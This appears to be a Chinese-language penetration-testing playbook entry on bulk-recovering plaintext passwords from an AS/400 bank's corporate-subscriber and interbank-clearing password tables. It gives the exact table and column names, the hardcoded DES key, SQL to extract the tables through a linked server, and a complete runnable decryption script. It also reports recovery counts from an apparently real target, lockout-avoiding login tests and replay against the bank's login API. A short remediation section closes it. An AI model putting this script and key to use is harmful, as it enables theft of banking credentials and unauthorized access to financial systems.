# AS/400 BEE 企业渠道口令：静态 DES-ECB + base-48 打包 → 全量离线还原

> 适用：IBM i / OS/400 上的 Banca 7x24（BEE）企业订户与银行清算口令表。
> 本条目只描述算法与取数方式；口令明文不入库，复用时按现场自行解出。

## 0. 30 秒判据（先判模式，再决定要不要动手）

三个条件同时成立即可按本条走，**不要**送 hashcat：

1. 口令列是 `CHAR(12)` / 24 位 hex（经 MSDASQL 链接服务器回传时通常已渲染成 hex）；
2. 表里大量行是 `404040404040404040404040`（12×0x40，EBCDIC 空格，表示"未设口令"）；
3. 把非空行按 `cp037` 解码后，12 个字符的码点都落在 `0x20..0x4F`（即 `0x20 + digit`，digit ∈ 0..47）。

反例：长度 8/16/32 的 hex、带 `$`/`{SSHA}` 前缀、每行长度不一 → 不是本条。

## 1. 前置条件

- **一条对 AS/400 库的只读通道**（任一即可）：
  - 内网一台能执行命令的 Windows 主机 + MSSQL 链接服务器 `[AS]`（MSDASQL → IBM i ODBC），用
    `OPENQUERY([AS], 'SELECT ...')` 透传（不需要 sysadmin，只要链接服务器映射了远端凭据）；
  - 直接 IBM i Access ODBC / FTP 取物理文件导出；
  - 一份库/表备份。
- 本地 `python3` + `pycryptodome`（`pip install pycryptodome`）；`openssl` 3 用于独立复核。
- **纪律：只读 SELECT**。不要 UPDATE 口令字段；解出的明文不要写进报告正文与截图。

## 2. 表与字段

| 表 | 用途 | 账号列 | 口令列 | 状态列 |
|---|---|---|---|---|
| `ATE400FXX.ATEPWA` | 企业订户（7x24 企业渠道） | `PWABON` | `PWAPSW` | `PWASTS` |
| `ATE7X24F.ATEPWA` | 同上（另一环境/分区） | `PWABON` | `PWAPSW` | `PWASTS` |
| `ATE7X24F.ATEBCO` | **64 家银行的跨行清算口令** | `PWBANC`（银行码） | `PWBPSW` | `PWBSTS` |

辅助列：`PWACUI`（个人 CUIL，绝大多数为空）、`PWBANC`/`PWBDES`（银行码与名称）。

实测规模可作参照（同一目标两个分区）：`ATE400FXX.ATEPWA` 254 行、`ATE7X24F.ATEPWA` 265 行、
`ATEBCO` 62~64 行。行数与内容会随环境变化，不要当常量。

取数（只读，经链接服务器）：

```sql
SELECT * FROM OPENQUERY([AS],
  'SELECT PWABON, PWAPSW, PWASTS, PWACUI FROM ATE400FXX.ATEPWA');
-- 银行清算口令
SELECT * FROM OPENQUERY([AS],
  'SELECT PWBANC, PWBPSW, PWBSTS FROM ATE7X24F.ATEBCO');
```

单列拼一行导出（避免宽表截断，行数大时 gzip+base64 回传）：

```sql
SELECT 'P|'+PWABON+'|'+PWAPSW FROM ATE400FXX.ATEPWA;
```

## 3. 算法（两层，缺一不可）

**外层——base-48 打包**：12 个 EBCDIC(cp037) 字符承载 8 字节。每 3 个符号 = 16 bit 大端：

```
digit = ord(char) - 0x20            # 0..47
v     = d0 + 48*d1 + 2304*d2        # 2304 = 48^2
byte0, byte1 = v >> 8, v & 0xff     # 4 组共 8 字节
```

注意第三位实际只取 0..28（`48*48*29 = 66816 >= 65536`），所以合法行里 `d2 <= 28`；
解码时对 `d2 > 28` 或 `0x40` 空白行要单独处理。

**内层——DES-ECB**：`DES.new(b'BANCO341', MODE_ECB).decrypt(8 字节)`，无 IV、无填充（正好 8 字节）。

**密钥来源**：`ATE400OXX` 源码中 `ATEPWD` 模块的数据区常量 `PWDCTL`，其前 8 字符即 `BANCO341`
（DES 只取前 8 字节；`341` 同时也是该行的银行码）。这是**源码/数据区里的静态常量，不是猜的**，也不需要爆破。

## 4. 完整脚本（可直接跑）

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import sys, csv, argparse
from Crypto.Cipher import DES

KEY = b'BANCO341'          # ATE400OXX.ATEPWD 数据区 PWDCTL 前 8 字符
DIGIT_BASE = 0x20          # 符号 = 0x20 + digit, digit in 0..47


def is_blank(h):
    """未设口令 = 12 x 0x40。必须先判，否则 base-48 解包溢出。"""
    if not h or h in ('<NULL>', ''):
        return True
    try:
        b = bytes.fromhex(h)
    except ValueError:
        return False
    return len(b) > 0 and set(b) == {0x40}


def unpack_b48(hexstr):
    chars = bytes.fromhex(hexstr).decode('cp037')
    ds = []
    for ch in chars:
        d = ord(ch) - DIGIT_BASE
        if not (0 <= d <= 47):
            raise ValueError('bad symbol %r ord=0x%02x' % (ch, ord(ch)))
        ds.append(d)
    out = bytearray()
    for j in range(len(ds) // 3):
        v = ds[3*j] + 48*ds[3*j+1] + 2304*ds[3*j+2]
        if v > 0xFFFF:
            raise ValueError('digit overflow (blank row not filtered?)')
        out += bytes([(v >> 8) & 0xFF, v & 0xFF])
    return bytes(out)


def pack_b48(ct):
    """逆运算：8 字节 -> 12 EBCDIC 字符 -> hex（回环校验用）"""
    chars = []
    for j in range(len(ct) // 2):
        v = (ct[2*j] << 8) | ct[2*j+1]
        chars += [chr(DIGIT_BASE + v % 48),
                  chr(DIGIT_BASE + (v // 48) % 48),
                  chr(DIGIT_BASE + v // 2304)]
    return ''.join(chars).encode('cp037').hex()


def decrypt8(hexstr):
    return DES.new(KEY, DES.MODE_ECB).decrypt(unpack_b48(hexstr))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--hex'); ap.add_argument('--tsv')
    ap.add_argument('--col', default='PWAPSW'); ap.add_argument('--col-abon', default=None)
    ap.add_argument('--selftest', action='store_true')
    a = ap.parse_args()

    if a.selftest:
        ct = bytes(range(8)); h = pack_b48(ct)
        assert unpack_b48(h) == ct
        print('[+] round-trip OK', h); return 0

    if a.hex:
        h = a.hex.strip()
        if is_blank(h):
            print('BLANK (12x0x40)'); return 0
        pt = decrypt8(h)
        rt = pack_b48(DES.new(KEY, DES.MODE_ECB).encrypt(pt))
        print('plain :', repr(pt.decode('ascii', 'replace')))
        print('roundtrip=%s' % (rt.lower() == h.lower()))
        return 0 if all(32 <= c < 127 for c in pt) else 2

    if a.tsv:
        ok = blank = bad = 0
        for i, row in enumerate(csv.DictReader(open(a.tsv, encoding='utf-8'), delimiter='\t'), 1):
            h = (row.get(a.col) or '').strip()
            ab = (row.get(a.col_abon) or '') if a.col_abon else ''
            if is_blank(h):
                blank += 1; print('%4d %-12s BLANK' % (i, ab)); continue
            try:
                pt = decrypt8(h)
                if not all(32 <= c < 127 for c in pt):
                    raise ValueError('non-printable')
                rt = pack_b48(DES.new(KEY, DES.MODE_ECB).encrypt(pt))
                if rt.lower() != h.lower():
                    raise ValueError('roundtrip mismatch')
                ok += 1; print('%4d %-12s OK %s' % (i, ab, pt.decode('ascii').strip()))
            except Exception as e:
                bad += 1; print('%4d %-12s FAIL %s' % (i, ab, e))
        print('rows=%d ok=%d blank=%d fail=%d' % (ok+blank+bad, ok, blank, bad))
        return 0 if bad == 0 else 2

    ap.print_help(); return 1


if __name__ == '__main__':
    sys.exit(main())
```

跑法：

```bash
python3 atepwa_des_b48_recover.py --selftest
python3 atepwa_des_b48_recover.py --tsv dump_ATEPWA.tsv --col PWAPSW --col-abon PWABON
python3 atepwa_des_b48_recover.py --hex <24 位 hex>
```

## 5. 判据（四选三即可确认算法与密钥无误）

1. **可打印且字符集闭合**：解出的 8 字节全部落在 `[0-9A-Z=]`（37 符号）。随机密钥命中概率
   `(37/256)^8 ≈ 2.3e-7`；几百行全中不可能是巧合。
2. **字节级回环**：`pack_b48(DES.encrypt(明文)) == 原密文 hex`，逐行一致。
3. **空白行结构**：未设口令行恰为 12×0x40；过滤后 `fail=0`。
4. **语义相关性**：明文常与企业/机构简称强相关（企业名缩写 + 数字），清算口令常以银行码开头
   （如 `M341…`，341 为对应银行码）。

本环境实测：`ATE400FXX.ATEPWA` 254 行 → 210 ok / 44 blank / 0 fail（210 个互不重复明文，
覆盖 211 个不同企业 CUIT）；`ATE7X24F.ATEPWA` 265 → 214 ok / 51 blank；`ATEBCO` 62~64 → 62 ok。

## 6. 独立实现复核（排除「只有我的库能解」）

```bash
# 42414e434f333431 = "BANCO341"
printf '%s' '<ct8hex>' | xxd -r -p | \
  openssl enc -d -des-ecb -K 42414e434f333431 -nopad -provider legacy -provider default | xxd -p
```

OpenSSL 3 默认不加载 legacy provider；**漏掉 `-provider legacy` 会报 `Error setting cipher DES-ECB`
且 stdout 为空**，很容易被误判成"解不出来"。

## 7. 失败排查

| 现象 | 含义 | 处理 |
|---|---|---|
| `bad symbol` / `ord=0x..` 越界 | 不是 0x20+digit 编码；或按 utf-8/latin1 解了 | 用 `cp037`；确认字段确是 PWAPSW |
| `digit overflow` / `int too big to convert` | 空白行（12×0x40）未过滤就 unpack | 先 `is_blank()` 跳过 |
| 解出乱码 / 控制字符 | key 错；或其实是 3DES/CBC | 回 §5 第 1、2 条判据；CBC 需要 IV 且不会全行字符集闭合 |
| 只有部分行能解、其余乱码 | key 被取多/少字节（源码常量不是 8 位时只取前 8） | 确认 `PWDCTL` 取值 |
| 明文可打印但业务登录失败 | 该行是历史/停用口令，或该渠道已改密 | 看状态列（PWASTS）；只对 1 个账号做单次验证，避免锁定 |
| openssl 无输出 | 缺 `-provider legacy` | 加上（见 §6） |

## 8. 影响面与边界（写报告时必须区分）

- **属于机制级缺陷**：口令以「静态密钥 + 可逆 ECB」存储，任何只读权限持有者（或一份无 salt 的库备份）
  都能离线还原全量明文，等同于凭据泄露；这不是"口令强度不足"，不能报成暴破。
- **影响渠道是 BEE / Banca 7x24 企业对公与代扣**，明文格式 8 字符 `[0-9A-Z=]`。
- **不要与 Home Banking 口令混为一谈**：hb3 首次激活是 6 位数字 clave，bee3 登录用 RedLink
  `usuario+password`，与本表的 `PWABON+PWAPSW` 不是同一命名空间。本环境的实测是：拿这些
  abonado/明文去撞 bee3 `/sfa-bee/rest-api/sfa/alias` 全部返回 406/05（凭据不正确），7/7 阴性。
  所以本条目应作为「面级证据 / 口令存储机制缺陷」交付，而不是"等价网银凭据"。
- 同一把 key 也保护 `ATEBCO` 的**银行间清算口令**——这是比企业订户更敏感的接口凭据面。

## 9. 修复建议（报告用）

1. 立即把 `ATE400OXX.ATEPWD` 中的 `PWDCTL` 从源码/数据区移出，改为密钥库（且按环境分密钥）。
2. 口令存储改为加盐慢哈希（PBKDF2/bcrypt/argon2），需要可逆的场景改用 KMS 信封加密 + 逐行 IV。
3. 轮换全部企业订户口令与 `ATEBCO` 清算口令（已可离线还原即视为泄露）。
4. 收紧对 AS/400 表的只读授权：撤销不必要的链接服务器/OPENQUERY 映射，链接服务器凭据改用最小权限账号。

## 10. 关联

- 取数通道（MSSQL 链接服务器 `[AS]` → AS/400 的 OPENQUERY 透传）见库内
  `mssql-linkedserver-as400-openquery-account-balance-fullread`。
- 同族「可逆加密 = 明文」的判据与工程化写法见 `adintar-des-hardcoded-key-offline-cred-recovery`
  （同样是静态 DES key + ECB，只是外层打包方式不同：那条是 32 hex，本条是 base-48 的 12 字符）。